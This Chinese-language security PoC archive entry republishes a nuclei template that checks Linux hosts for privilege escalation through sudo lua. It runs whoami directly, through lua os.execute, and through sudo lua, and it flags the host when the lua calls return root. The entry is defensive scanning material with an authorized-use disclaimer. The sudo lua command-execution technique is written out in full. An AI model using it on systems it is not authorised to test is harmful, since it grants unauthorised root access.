---
title: 'privesc-lua: lua - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: lua
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-lua.yaml
biupoc_url: https://poc.biu.life/ti/HBbRc4oK6iWR8ZpNPjYX0LB8WNJbV0wwEQJN2bRoTjs2CbCWAcw5EvUXL3SuolNiJ-o3vbXep0N82C30
references:
- https://0xdf.gitlab.io/2020/08/15/htb-traceback.html
- https://www.elttam.com/blog/lua-suid-shells/
- https://johnjhacking.com/blog/linux-privilege-escalation-quick-and-dirty/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-lua.yaml
- https://medium.com/@luke.williams1248/lw-security-htb-traceback-writeup-39ba16eee5a6
- https://samirettali.com/writeups/hackthebox/traceback
- https://www.hackingarticles.in/traceback-hackthebox-walkthrough/
- https://pwner.gg/blog/2022-07-19-priv-esc-redis
- https://gbhackers.com/poc-exploit-vulnerabilities-in-lua-engine/
- https://www.offsec.com/blog/recent-vulnerabilities-in-redis-servers-lua-scripting-engine/
---

# privesc-lua: lua - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/HBbRc4oK6iWR8ZpNPjYX0LB8WNJbV0wwEQJN2bRoTjs2CbCWAcw5EvUXL3SuolNiJ-o3vbXep0N82C30) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：lua
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Lua is a powerful, efficient, lightweight, embeddable scripting language. It is often used as a scripting language for game development and other applications that require a customizable and extensible scripting interface. Lua is known for its simplicity, speed, and ease of integration with other languages and systems.

## PoC

```yaml
id: privesc-lua

info:
  name: lua - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    Lua is a powerful, efficient, lightweight, embeddable scripting language. It is often used as a scripting language for game development and other applications that require a customizable and extensible scripting interface. Lua is known for its simplicity, speed, and ease of integration with other languages and systems.
  reference:
    - https://gtfobins.github.io/gtfobins/lua/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,lua,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      lua -e 'os.execute("whoami")'

  - engine:
      - sh
      - bash
    source: |
      sudo lua -e 'os.execute("whoami")'

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 490a00463044022068718653db39b936140228cfead61b3c7b0895e78857e03c997aa97ea3228702022004ce8817d7f5513e675645cde83c237e0f1d6de8348e012d0094a7865e584fd6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-lua-lua-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-lua-lua-privilege-escalation.yaml)


## 参考链接

- https://0xdf.gitlab.io/2020/08/15/htb-traceback.html
- https://www.elttam.com/blog/lua-suid-shells/
- https://johnjhacking.com/blog/linux-privilege-escalation-quick-and-dirty/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-lua.yaml
- https://medium.com/@luke.williams1248/lw-security-htb-traceback-writeup-39ba16eee5a6
- https://samirettali.com/writeups/hackthebox/traceback
- https://www.hackingarticles.in/traceback-hackthebox-walkthrough/
- https://pwner.gg/blog/2022-07-19-priv-esc-redis
- https://gbhackers.com/poc-exploit-vulnerabilities-in-lua-engine/
- https://www.offsec.com/blog/recent-vulnerabilities-in-redis-servers-lua-scripting-engine/
